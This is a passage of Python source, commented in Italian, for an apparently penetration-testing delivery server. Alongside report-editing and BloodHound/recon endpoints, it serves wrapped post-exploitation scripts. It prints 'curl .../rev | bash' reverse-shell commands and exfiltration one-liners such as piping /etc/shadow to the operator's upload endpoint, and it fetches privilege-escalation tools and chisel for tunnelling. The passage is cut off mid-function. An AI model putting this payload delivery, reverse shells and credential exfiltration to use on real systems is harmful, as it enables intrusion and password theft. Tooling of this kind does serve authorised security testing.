        """Ricerca CVE/moduli nel db LOCALE di Metasploit (mai online)."""
        from lib.report import msf_search
        try:
            res = msf_search(q, limit=30)
        except Exception as e:  # noqa: BLE001
            self._send_json({"ok": False, "error": str(e)}, status=500)
            return
        self._send_json(res, status=200 if res.get("ok") else 400)

    def _api_report_lib_search(self, q: str) -> None:
        """Ricerca nella libreria di finding generici (offline)."""
        try:
            from lib.findinglib import library_search
            results = []
            for e in library_search(q, limit=10):
                item = {"id": e["id"], "title": e["title"],
                        "category": e.get("category", ""),
                        "severity": e.get("severity", ""),
                        "cwe": e.get("cwe", ""),
                        "cvss_vector": e.get("cvss_vector", ""),
                        "cvss": f"{e['cvss']:.1f}" if "cvss" in e else "",
                        "mitre": e.get("mitre") or [],
                        "description": e.get("description", ""),
                        "impact": e.get("impact", ""),
                        "remediation": e.get("remediation", ""),
                        "verification": e.get("verification", ""),
                        "refs": " ".join(e.get("refs") or [])}
                results.append(item)
            self._send_json({"ok": True, "source": "library", "results": results})
        except Exception as e:  # noqa: BLE001
            self._send_json({"ok": False, "error": str(e)}, status=500)

    def _api_report_asset(self) -> None:
        """Upload di un'immagine (evidenza/logo/firma) in reports/<slug>/evidence/."""
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            filename = os.path.basename(str(body.get("filename", "")).strip())
            data_b64 = str(body.get("data", ""))
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, REPORTS_DIR, PROJECT_ROOT as _PR
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        ext = os.path.splitext(filename)[1].lower()
        if ext not in (".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg"):
            self._send_json({"ok": False, "error": "Formato non supportato (png/jpg/gif/webp/svg)"},
                            status=400)
            return
        try:
            raw = base64.b64decode(data_b64, validate=True)
        except Exception:
            self._send_json({"ok": False, "error": "Dati immagine non validi"}, status=400)
            return
        if len(raw) > 15 * 1024 * 1024:
            self._send_json({"ok": False, "error": "Immagine troppo grande (max 15 MB)"},
                            status=400)
            return
        safe = re.sub(r"[^a-zA-Z0-9_.-]+", "_", filename) or f"img{ext}"
        ev_dir = REPORTS_DIR / rep["slug"] / "evidence"
        ev_dir.mkdir(parents=True, exist_ok=True)
        dst = ev_dir / safe
        n = 1
        while dst.exists():
            dst = ev_dir / f"{os.path.splitext(safe)[0]}_{n}{ext}"
            n += 1
        try:
            dst.write_bytes(raw)
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)
            return
        self._send_json({"ok": True, "path": str(dst.relative_to(_PR))})

    # blocchi @@AUTO:@@/@@SEZ:@@ del template coperti da ciascuno step del wizard
    _STEP_MD_BLOCKS = {
        "info": ("__yaml__",),
        "contatti": ("AUTO:contatti", "AUTO:versioni"),
        "approccio": ("AUTO:approccio", "AUTO:metodologia", "SEZ:metodologia_note"),
        "perimetro": ("AUTO:perimetro",),
        "findings": ("AUTO:panoramica", "SEZ:panoramica_note", "AUTO:riepilogo",
                     "AUTO:rischio", "AUTO:findings"),
        "walkthrough": ("SEZ:compromissione", "SEZ:walkthrough"),
        "remediation": ("SEZ:remediation_breve", "SEZ:remediation_medio",
                        "SEZ:remediation_lungo"),
        "compromessi": ("AUTO:appendice_host", "AUTO:appendice_utenti",
                        "AUTO:appendice_bonifica", "AUTO:appendice_password",
                        "SEZ:appendice_note"),
        "stile": ("AUTO:firma",),
        "finale": ("SEZ:considerazioni", "AUTO:firma"),
    }

    def _api_report_section_md(self) -> None:
        """Markdown della sola sezione del wizard richiesta, calcolato sul draft
        corrente (meta+sections) con la stessa pipeline dell'anteprima."""
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            step = str(body.get("step", "")).strip()
            meta = body.get("meta")
            sections = body.get("sections")
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, preview_md
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        md = preview_md(rep["slug"],
                        meta if isinstance(meta, dict) else None,
                        sections if isinstance(sections, dict) else None)
        if md is None:
            self._send_json({"ok": False, "error": "File .md non trovato"}, status=404)
            return
        parts: list[str] = []
        for tag in self._STEP_MD_BLOCKS.get(step, ()):
            if tag == "__yaml__":
                m = re.match(r"^---\s*\n(.*?)\n---", md, re.S)
                if m:
                    parts.append("---\n" + m.group(1).strip() + "\n---")
                continue
            kind, _, name = tag.partition(":")
            pat = (r"<!--\s*@@" + kind + ":" + re.escape(name) + r"@@\s*-->"
                   r"(.*?)<!--\s*@@/" + kind + ":" + re.escape(name) + r"@@\s*-->")
            m = re.search(pat, md, re.S)
            if m and m.group(1).strip():
                parts.append(m.group(1).strip())
        self._send_json({"ok": True, "md": "\n\n".join(parts)})

    def _api_report_preview(self) -> None:
        """Anteprima live: markdown finale calcolato in memoria (nessun file toccato)."""
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            meta = body.get("meta")
            sections = body.get("sections")
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, preview_md
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        md = preview_md(rep["slug"],
                        meta if isinstance(meta, dict) else None,
                        sections if isinstance(sections, dict) else None)
        if md is None:
            self._send_json({"ok": False, "error": "File .md non trovato"}, status=404)
            return
        self._send_json({"ok": True, "md": md})

    def _api_report_preview_html(self) -> None:
        """Anteprima WYSIWYG: HTML renderizzato con la STESSA pipeline del PDF
        (pandoc + template slctrl + CSS inline). Accetta meta+sections oppure
        content (markdown grezzo dallo step Markdown del wizard)."""
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            meta = body.get("meta")
            sections = body.get("sections")
            content = body.get("content")
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, preview_md, render_report_html
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        meta_d = meta if isinstance(meta, dict) else None
        if isinstance(content, str) and content.strip():
            md = content
        else:
            md = preview_md(rep["slug"], meta_d,
                            sections if isinstance(sections, dict) else None)
        if md is None:
            self._send_json({"ok": False, "error": "File .md non trovato"}, status=404)
            return
        ok, res = render_report_html(md, meta_d)
        if not ok:
            self._send_json({"ok": False, "error": res}, status=500)
            return
        res = res.replace("<head>", '<head><base href="/">', 1)
        self._send_json({"ok": True, "html": res})

    def _api_report_raw(self) -> None:
        """Salvataggio del markdown grezzo (editor Markdown nel wizard)."""
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            content = str(body.get("content", ""))
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, report_md_path
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        if not content.strip():
            self._send_json({"ok": False, "error": "Contenuto vuoto"}, status=400)
            return
        try:
            report_md_path(rep["slug"]).write_text(content, encoding="utf-8")
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)
            return
        self._send_json({"ok": True})

    def _serve_report_image(self, slug: str, fname: str) -> None:
        if ".." in fname or "/" in fname:
            self.send_error(403)
            return
        from lib.report import REPORTS_DIR
        img = REPORTS_DIR / slug / "evidence" / fname
        if not img.is_file():
            self.send_error(404, "Immagine non trovata")
            return
        self._send_file_bytes(img)

    def _serve_report_asset_file(self, fname: str) -> None:
        if ".." in fname or "/" in fname:
            self.send_error(403)
            return
        from lib.report import REPORT_ROOT
        f = REPORT_ROOT / "assets" / fname
        if not f.is_file():
            self.send_error(404, "Asset non trovato")
            return
        self._send_file_bytes(f)

    def _send_file_bytes(self, path: Path) -> None:
        ctype = {".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
                 ".gif": "image/gif", ".webp": "image/webp",
                 ".svg": "image/svg+xml"}.get(path.suffix.lower(), "application/octet-stream")
        try:
            data = path.read_bytes()
        except OSError:
            self.send_error(500)
            return
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_report_raw(self, slug: str) -> None:
        if ".." in slug or "/" in slug:
            self.send_error(403)
            return
        from lib.report import find_report
        rep = find_report(slug)
        if rep is None:
            self.send_error(404, "Report non trovato")
            return
        try:
            data = Path(rep["md"]).read_bytes()
        except OSError:
            self.send_error(500)
            return
        fname = Path(rep["md"]).name
        self.send_response(200)
        self.send_header("Content-Type", "text/markdown; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", _content_disposition("attachment", fname))
        self.end_headers()
        self.wfile.write(data)

    def _serve_report_html(self, slug: str) -> None:
        """Anteprima WYSIWYG del report salvato: stesso HTML che finisce in weasyprint."""
        if ".." in slug or "/" in slug:
            self.send_error(403)
            return
        from lib.report import find_report, load_meta, render_report_html
        rep = find_report(slug)
        if rep is None:
            self.send_error(404, "Report non trovato")
            return
        try:
            md_text = Path(rep["md"]).read_text(encoding="utf-8", errors="replace")
        except OSError:
            self.send_error(500)
            return
        ok, res = render_report_html(md_text, load_meta(rep["slug"]) or {})
        if not ok:
            self.send_error(500, res)
            return
        res = res.replace("<head>", '<head><base href="/">', 1)
        data = res.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_report_template_html(self) -> None:
        """Anteprima WYSIWYG del template con dati di esempio."""
        from lib.report import render_template_html
        ok, res = render_template_html()
        if not ok:
            self.send_error(500, res)
            return
        res = res.replace("<head>", '<head><base href="/">', 1)
        data = res.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_reports_file(self, path: str) -> None:
        """Serve i file sotto reports/ (evidenze, loghi) per l'anteprima HTML."""
        name = path.lstrip("/")
        if ".." in name or "\0" in name:
            self.send_error(403)
            return
        from lib.report import REPORTS_DIR
        target = REPORTS_DIR / name[len("reports/"):]
        try:
            if not target.resolve().is_relative_to(REPORTS_DIR.resolve()):
                self.send_error(403)
                return
        except OSError:
            self.send_error(403)
            return
        if not target.is_file():
            self.send_error(404, "File non trovato")
            return
        self._send_file_bytes(target)

    def _serve_report_pdf(self, slug: str) -> None:
        if ".." in slug or "/" in slug:
            self.send_error(403)
            return
        from lib.report import find_report
        rep = find_report(slug)
        if rep is None or not rep["pdf"]:
            self.send_error(404, "PDF non trovato — genera prima il PDF con Build")
            return
        try:
            data = Path(rep["pdf"]).read_bytes()
        except OSError:
            self.send_error(500)
            return
        fname = Path(rep["pdf"]).name
        self.send_response(200)
        self.send_header("Content-Type", "application/pdf")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", _content_disposition("inline", fname))
        self.end_headers()
        self.wfile.write(data)

    def _serve_linseal(self, qs: dict) -> None:
        script_path = STATIC_ROOT / "linseal.sh"
        if not script_path.is_file():
            self.send_error(404, "linseal.sh non trovato in static/")
            return
        try:
            script = script_path.read_text(encoding="utf-8")
        except OSError:
            self.send_error(500)
            return

        flags = qs.get("f", [""])[0] if "f" in qs else parsed_query_flags(self.path)
        args_line = ""
        if flags:
            parts = []
            if "o" in flags:
                parts.append("-o")
            if "s" in flags:
                parts.append("-s")
            if "l" in flags:
                parts.append("-l")
            if parts:
                args_line = " ".join(parts)

        srv_port = _server.server_address[1] if _server else _srv_port

        if args_line:
            wrapper = f'#!/bin/sh\n_LINSEAL_SELF=$(mktemp /tmp/linseal.XXXXXX 2>/dev/null || mktemp /dev/shm/linseal.XXXXXX)\ntrap "rm -f \\"$_LINSEAL_SELF\\"" EXIT\ncat > "$_LINSEAL_SELF" <<\'__LINSEAL_EOF__\'\n{script}\n__LINSEAL_EOF__\nchmod +x "$_LINSEAL_SELF"\nexport LHOST="{_lhost}"\nexport SLPORT="{srv_port}"\n"$_LINSEAL_SELF" {args_line}\n'
        else:
            wrapper = f'#!/bin/sh\nexport LHOST="{_lhost}"\nexport SLPORT="{srv_port}"\n' + script

        self._send_text(wrapper)

    def _serve_winseal(self, qs: dict) -> None:
        script_path = STATIC_ROOT / "winseal.ps1"
        if not script_path.is_file():
            self.send_error(404, "winseal.ps1 non trovato in static/")
            return
        try:
            script = script_path.read_text(encoding="utf-8")
        except OSError:
            self.send_error(500)
            return

        flags = qs.get("f", [""])[0] if "f" in qs else parsed_query_flags(self.path)
        args_line = ""
        if flags:
            parts = []
            if "o" in flags:
                parts.append("-Save")
            if "s" in flags:
                parts.append("-Silent")
            if "l" in flags:
                parts.append("-Loot")
            args_line = " ".join(parts)

        srv_port = _server.server_address[1] if _server else _srv_port

        # Lo script viene wrappato in uno scriptblock invocato con gli argomenti:
        # il param() resta il primo statement del blocco, quindi il binding
        # di -Save/-Silent/-Loot funziona anche quando eseguito via iex.
        wrapper = (
            f'$env:LHOST="{_lhost}";$env:SLPORT="{srv_port}";\n'
            f"& {{\n{script}\n}} {args_line}\n"
        )
        self._send_text(wrapper)

    def _serve_slrecon(self, qs: dict) -> None:
        script_path = STATIC_ROOT / "slrecon.sh"
        if not script_path.is_file():
            self.send_error(404, "slrecon.sh non trovato in static/")
            return
        try:
            script = script_path.read_text(encoding="utf-8")
        except OSError:
            self.send_error(500)
            return

        flags = qs.get("f", [""])[0] if "f" in qs else parsed_query_flags(self.path)
        args_line = ""
        if flags:
            parts = []
            if "o" in flags:
                parts.append("-o")
            if "s" in flags:
                parts.append("-s")
            if "l" in flags:
                parts.append("-l")
            if parts:
                args_line = " ".join(parts)

        srv_port = _server.server_address[1] if _server else _srv_port

        # Sempre da file: lo script rilancia se stesso per le wordlist.
        wrapper = f'#!/bin/sh\n_SLRECON_SELF=$(mktemp /tmp/slrecon.XXXXXX 2>/dev/null || mktemp /dev/shm/slrecon.XXXXXX)\ntrap "rm -f \\"$_SLRECON_SELF\\"" EXIT\ncat > "$_SLRECON_SELF" <<\'__SLRECON_EOF__\'\n{script}\n__SLRECON_EOF__\nchmod +x "$_SLRECON_SELF"\nexport LHOST="{_lhost}"\nexport SLPORT="{srv_port}"\nsh "$_SLRECON_SELF" {args_line} "$@"\n'

        self._send_text(wrapper)

    def _redirect(self, location: str) -> None:
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _serve_recon_list(self, query: str) -> None:
        from lib.recon import scan_path
        found = scan_path(query)
        if found is not None:
            self._redirect(f"/recon/{found.name}")
        else:
            self._send_html(_page_recon_list(query))

    def _serve_recon(self, rest: str, query: str) -> None:
        """/recon/<id> e /recon/<id>/raw/<file>."""
        from lib.recon import read_meta, scan_path
        ref, _, tail = rest.partition("/")
        scan_dir = scan_path(unquote(ref))
        if scan_dir is None:
            self.send_error(404, "Scansione non trovata")
        elif tail.startswith("raw/"):
            self._serve_recon_raw(scan_dir, unquote(tail[4:]))
        elif tail:
            self.send_error(404)
        elif ref != scan_dir.name:
            self._redirect(f"/recon/{scan_dir.name}" + (f"?{query}" if query else ""))
        else:
            meta = read_meta(scan_dir) or {}
            self._send_html(_page_recon_scan(scan_dir.name, str(meta.get("target") or "")))

    def _serve_recon_raw(self, scan_dir: Path, name: str) -> None:
        if not name or "\0" in name or name in (".", "..") or os.path.basename(name) != name:
            self.send_error(403)
            return
        target = scan_dir / "raw" / name
        if target.is_symlink() or not target.is_file():
            self.send_error(404, "File non trovato")
            return
        try:
            data = target.read_bytes()
        except OSError:
            self.send_error(500)
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_bloodhound(self, ref: str) -> None:
        from lib.bloodhound import collection_path, read_meta
        from lib.bloodhound_web import page_graph
        path = collection_path(ref)
        meta = read_meta(path) if path else None
        if meta is None:
            self.send_error(404, "Raccolta non trovata")
            return
        self._send_html(_base_html(f"BloodHound #{ref}", page_graph(meta), active="bloodhound"))

    def _api_bloodhound(self, rest: str, qs: dict) -> None:
        from lib.bloodhound import collection_path, explain, load_graph, read_meta
        ref, _, action = rest.partition("/")
        path = collection_path(ref)
        if path is None:
            self._send_json({"error": "Raccolta non trovata"}, status=404)
            return
        try:
            graph = load_graph(path)
        except (OSError, ValueError, KeyError):
            self._send_json({"error": "Raccolta non leggibile: caricala di nuovo"}, status=500)
            return
        get = lambda key: qs.get(key, [""])[0]  # noqa: E731
        if action == "":
            meta = read_meta(path) or {}
            self._send_json({"goals": graph.goals(), "findings": graph.findings(),
                             "adcs": "CertTemplate" in meta.get("counts", {})})
            return
        if action == "search":
            self._send_json({"results": graph.search(get("q"))})
            return
        wanted = {"node": ["node"], "edge": ["from", "to"],
                  "graph": ["node"] + (["to"] if get("to") else [])}.get(action)
        if wanted is None or any(get(key) not in graph.nodes for key in wanted):
            self._send_json({"error": "Oggetto non presente in questa raccolta"}, status=404)
        elif action == "node":
            self._send_json(graph.detail(get("node")))
        elif action == "edge":
            self._send_json({"rights": explain(graph, get("from"), get("to"))})
        elif get("mode") == "path":
            goal = get("to")
            self._send_json({**graph.paths(get("node"), goal),
                             "goal": graph.brief(goal) if goal else None})
        else:
            view = {"inbound": graph.inbound, "direct": graph.direct}.get(get("mode"), graph.reach)
            self._send_json(view(get("node")))

    def _api_bloodhound_upload(self) -> None:
        from lib.bloodhound import MAX_UPLOAD, ImportFailed, save_collection
        if _int_param({"n": [self.headers.get("Content-Length", "")]}, "n") > MAX_UPLOAD:
            self.close_connection = True
            self._send_json({"ok": False, "error": "File troppo grandi (massimo 256 MB)"}, status=413)
            return
        files = list(_multipart_files(self._read_body(), self.headers.get("Content-Type", "")))
        if not files:
            self._send_json({"ok": False, "error": "Nessun file ricevuto"}, status=400)
            return
        try:
            meta = save_collection(files)
        except ImportFailed as exc:
            self._send_json({"ok": False, "error": str(exc)}, status=400)
            return
        except OSError as exc:
            self._send_json({"ok": False, "error": f"Salvataggio non riuscito: {exc}"}, status=500)
            return
        host = self.headers.get("Host", "")
        self._send_json({"ok": True, "id": meta["id"], "domains": meta["domains"],
                         "url": f"http://{host}/bloodhound/{meta['id']}"})

    def _api_bloodhound_delete(self) -> None:
        # Come per /api/recon/delete: niente richieste da altri siti.
        if self.headers.get_content_type() != "application/json":
            self._send_json({"ok": False, "error": "Richiesto application/json"}, status=415)
            return
        from lib.bloodhound import delete_collection
        try:
            ref = json.loads(self._read_body())["id"]
            found = isinstance(ref, str) and delete_collection(ref)
        except (ValueError, KeyError, TypeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        except OSError as exc:
            self._send_json({"ok": False, "error": f"Eliminazione non completata: {exc}"}, status=500)
            return
        self._send_json({"ok": True} if found else {"ok": False, "error": "Raccolta non trovata"},
                        status=200 if found else 404)

    def _api_recon_delete(self) -> None:
        # Un altro sito aperto nel browser non può inviare application/json
        # senza un preflight, che qui non viene mai accettato.
        if self.headers.get_content_type() != "application/json":
            self._send_json({"ok": False, "error": "Richiesto application/json"}, status=415)
            return
        try:
            scan_id = json.loads(self._read_body())["id"]
        except (ValueError, KeyError, TypeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.recon import delete_scan, scan_path
        if not isinstance(scan_id, str) or scan_path(scan_id) is None:
            self._send_json({"ok": False, "error": "Scansione non trovata"}, status=404)
            return
        ok, message = delete_scan(scan_id)
        self._send_json({"ok": True} if ok else {"ok": False, "error": message},
                        status=200 if ok else 409)

    def _api_recon(self, ref: str, qs: dict) -> None:
        from lib.recon import read_events, read_meta, scan_path
        scan_dir = scan_path(unquote(ref))
        # meta prima degli eventi: se dice "done", gli eventi sono completi.
        meta = read_meta(scan_dir) if scan_dir is not None else None
        if meta is None:
            self._send_json({"error": "Scansione non trovata"}, status=404)
            return
        after = qs.get("after", ["0"])[0]
        if not re.fullmatch(r"[0-9]{1,15}", after):
            self._send_json({"error": "after deve essere un intero"}, status=400)
            return
        get = lambda key: qs.get(key, [""])[0]  # noqa: E731
        events, last_seq = read_events(scan_dir, int(after), get("type"), get("port"),
                                       get("state"), get("q"))
        payload = {"meta": meta, "events": events, "last_seq": last_seq}
        if qs.get("summary", [""])[0] == "1" and events:
            from lib.recon_summary import port_summaries
            payload["summary"] = port_summaries(scan_dir)
        self._send_json(payload)

    def _serve_loot_raw(self, name: str) -> None:
        if ".." in name or "/" in name or "\\" in name or "\0" in name:
            self.send_error(403)
            return
        target = LOOT_ROOT / name
        if not target.is_file():
            self.send_error(404, "File non trovato")
            return
        try:
            data = target.read_bytes()
        except OSError:
            self.send_error(500)
            return
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", _content_disposition("attachment", target.name))
        self.end_headers()
        self.wfile.write(data)


class _QuietTCPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    # Un thread per connessione: con uno solo, una connessione inattiva del
    # browser bloccherebbe il polling della pagina Recon e i download.
    allow_reuse_address = True
    daemon_threads = True

    def handle_error(self, request, client_address):
        pass


def start(port: int | None = None, lhost: str | None = None, lport: int | None = None) -> str:
    global _server, _thread, _lhost, _lport, _srv_port

    if _server is not None:
        return f"Server già attivo su porta {_server.server_address[1]}."

    if port is None:
        port = _srv_port
    _srv_port = port

    _lhost = lhost or get_default_ip()
    if lport is not None:
        _lport = lport

    try:
        _server = _QuietTCPServer(("", port), SlRequestHandler)
    except OSError as exc:
        return f"Impossibile avviare il server sulla porta {port}: {exc}"

    _thread = threading.Thread(target=_server.serve_forever, daemon=True)
    _thread.start()

    base = f"http://{_lhost}:{port}"
    out = [
        f"Server attivo su \033[92m{base}\033[0m  "
        f"(LHOST={_lhost}  LPORT={_lport})",
        "",
        f"  \033[96mSLWeb:\033[0m            {base}",
        f"  \033[96mDelivery panel:\033[0m   {base}/delivery",
        "",
        f"  curl {base}/upgrade | bash",
        f"  curl {base}/rev | bash",
        f"  curl {base}/sh | bash",
    ]
    if STATIC_ROOT.is_dir():
        static_files = sorted(f for f in STATIC_ROOT.iterdir() if f.is_file() and not f.name.startswith("."))
        if static_files:
            out.append("")
            for f in static_files:
                name = f.name
                if name.endswith(".sh"):
                    out.append(f"  curl {base}/{name} | bash")
                elif name.endswith(".exe"):
                    out.append(f"  curl {base}/{name} -o {name}")
                else:
                    out.append(f"  curl {base}/{name} -o {name} && chmod +x {name}")
    return "\n".join(out)


def stop() -> str:
    global _server, _thread
    if _server is None:
        return "Nessun server attivo."
    _server.shutdown()
    _server.server_close()
    _server = None
    _thread = None
    return "Server arrestato."


def is_running() -> bool:
    return _server is not None


def status() -> str:
    if _server is None:
        return "Server non attivo."
    port = _server.server_address[1]
    return f"Server attivo su http://{_lhost}:{port}  (LHOST={_lhost}  LPORT={_lport})"


# ---------------------------------------------------------------------------
# Catalogo tool di post-exploitation da scaricare in static/
# ---------------------------------------------------------------------------

TOOL_CATALOG: list[dict[str, str]] = [
    {
        "name": "linpeas.sh",
        "url": "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh",
        "desc": "LinPEAS — Linux Privilege Escalation",
    },
    {
        "name": "winPEASx64.exe",
        "url": "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe",
        "desc": "WinPEAS x64 — Windows Privilege Escalation",
    },
    {
        "name": "winPEASx86.exe",
        "url": "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx86.exe",
        "desc": "WinPEAS x86 — Windows Privilege Escalation",
    },
    {
        "name": "pspy64",
        "url": "https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64",
        "desc": "pspy — monitor processi senza root",
    },
    {
        "name": "pspy32",
        "url": "https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32",
        "desc": "pspy — monitor processi senza root (32bit)",
    },
    {
        "name": "linpeas_linux_amd64",
        "url": "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas_linux_amd64",
        "desc": "LinPEAS binario statico — no bash/sh necessario",
    },
    {
        "name": "linux-exploit-suggester.sh",
        "url": "https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh",
        "desc": "Linux Exploit Suggester — suggerisce exploit kernel",
    },
    {
        "name": "linenum.sh",
        "url": "https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh",
        "desc": "LinEnum — enumerazione Linux classica",
    },
]


def _download_file(url: str, dest: Path) -> bool:
    try:
        subprocess.run(
            ["curl", "-sL", "--fail", "-o", str(dest), url],
            timeout=120, check=True,
        )
        return True
    except (subprocess.CalledProcessError, subprocess.TimeoutExpired, FileNotFoundError):
        pass
    try:
        subprocess.run(
            ["wget", "-q", "-O", str(dest), url],
            timeout=120, check=True,
        )
        return True
    except (subprocess.CalledProcessError, subprocess.TimeoutExpired, FileNotFoundError):
        pass
    return False


def fetch_tools(force: bool = False) -> str:
    STATIC_ROOT.mkdir(parents=True, exist_ok=True)
    lines: list[str] = []
    ok = 0
    skip = 0
    fail = 0

    for entry in TOOL_CATALOG:
        dest = STATIC_ROOT / entry["name"]
        if dest.exists() and not force:
            skip += 1
            lines.append(f"  \033[90m[skip]\033[0m {entry['name']}  (già presente)")
            continue
        print(f"  \033[93m[download]\033[0m {entry['name']}...")
        if _download_file(entry["url"], dest):
            size = dest.stat().st_size
            if size > 1_048_576:
                label = f"{size / 1_048_576:.1f} MB"
            else:
                label = f"{size / 1024:.1f} KB"
            ok += 1
            lines.append(f"  \033[92m[ok]\033[0m {entry['name']}  ({label})")
        else:
            fail += 1
            lines.append(f"  \033[91m[errore]\033[0m {entry['name']}  — download fallito")
            if dest.exists():
                dest.unlink()

    summary = f"\nRisultato: {ok} scaricati, {skip} già presenti, {fail} errori"
    lines.append(summary)
    lines.append(f"Cartella: {STATIC_ROOT}")
    return "\n".join(lines)


def list_static() -> str:
    if _server is not None:
        port = _server.server_address[1]
        base = f"http://{_lhost}:{port}"
    else:
        base = "http://<LHOST>:2727"
    lines = [
        "\n\033[1mEndpoint dinamici:\033[0m",
        f"  curl {base}/upgrade | bash    \033[90m# Upgrade shell (socat/python pty)\033[0m",
        f"  curl {base}/upgrade2 | bash   \033[90m# Upgrade in-place (no nuova connessione)\033[0m",
        f"  curl {base}/rev | bash        \033[90m# Reverse shell Bash\033[0m",
        f"  curl {base}/sh | bash         \033[90m# Reverse shell Python\033[0m",
    ]
    if not STATIC_ROOT.is_dir():
        lines.append("\n\033[1mFile statici:\033[0m\n  Cartella static/ non trovata.")
        return "\n".join(lines)
    files = sorted(f for f in STATIC_ROOT.iterdir() if f.is_file() and not f.name.startswith("."))
    if not files:
        lines.append("\n\033[1mFile statici:\033[0m\n  Nessun file in static/. Usa 'serve fetch' per scaricare i tool.")
        return "\n".join(lines)
    lines.append(f"\n\033[1mFile statici ({len(files)}):\033[0m")
    for f in files:
        name = f.name
        if name.endswith(".sh"):
            lines.append(f"  curl {base}/{name} | bash")
        elif name.endswith(".exe"):
            lines.append(f"  curl {base}/{name} -o {name}")
        else:
            lines.append(f"  curl {base}/{name} -o {name} && chmod +x {name}")
    return "\n".join(lines)


def list_loot() -> str:
    if _server is not None:
        port = _server.server_address[1]
        base = f"http://{_lhost}:{port}"
    else:
        base = "http://<LHOST>:2727"

    items = _discover_loot()
    if not items:
        lines = [
            "\n\033[1mLoot:\033[0m\n  Nessun file ricevuto.",
            "",
            "\033[1mComandi dalla vulnbox:\033[0m",
            f'  curl -F "file=@/path/file" {base}/upload',
            f"  cat /etc/shadow | curl -X POST -d @- {base}/upload/shadow.txt",
            f"  curl -T /tmp/db.sqlite {base}/upload/db.sqlite",
        ]
        return "\n".join(lines)

    lines = [f"\n\033[1mLoot ({len(items)} file):\033[0m"]
    for i, it in enumerate(items, 1):
        preview = ""
        if it["is_text"] and it["preview"]:
            first_line = it["preview"].splitlines()[0][:60]
            preview = f"  \033[90m{first_line}\033[0m"
        lines.append(f"  [{i}] {it['name']}  ({it['size']})")
        if preview:
            lines.append(f"      {preview}")
    lines.append(f"\n  Cartella: {LOOT_ROOT}")
    return "\n".join(lines)


def read_loot(name: str) -> str | None:
    target = LOOT_ROOT / name
    if not target.is_file():
        return None
    try:
        return target.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None


def clear_loot() -> str:
    if not LOOT_ROOT.is_dir():
        return "Nessun file loot da eliminare."
    count = 0
    for f in LOOT_ROOT.iterdir():
        if f.is_file() and not f.name.startswith("."):
            f.unlink()
            count += 1
    return f"Eliminati {count} file dalla cartella loot/."


# ---------------------------------------------------------------------------
# Tunnel (chisel port-forwarding)
# ---------------------------------------------------------------------------

CHISEL_URL = "https://github.com/jpillora/chisel/releases/latest/download/chisel_{ver}_linux_amd64.gz"
CHISEL_BIN = STATIC_ROOT / "chisel"

_chisel_proc: subprocess.Popen | None = None
_chisel_server_port: int = 0
_tunnels: list[dict] = []


def _chisel_latest_version() -> str:
    """Get latest chisel version tag from GitHub."""
    try:
        out = subprocess.run(
            ["curl", "-sI", "https://github.com/jpillora/chisel/releases/latest"],
            capture_output=True, text=True, timeout=10,
        )
        for line in out.stdout.splitlines():
            if line.lower().startswith("location:"):
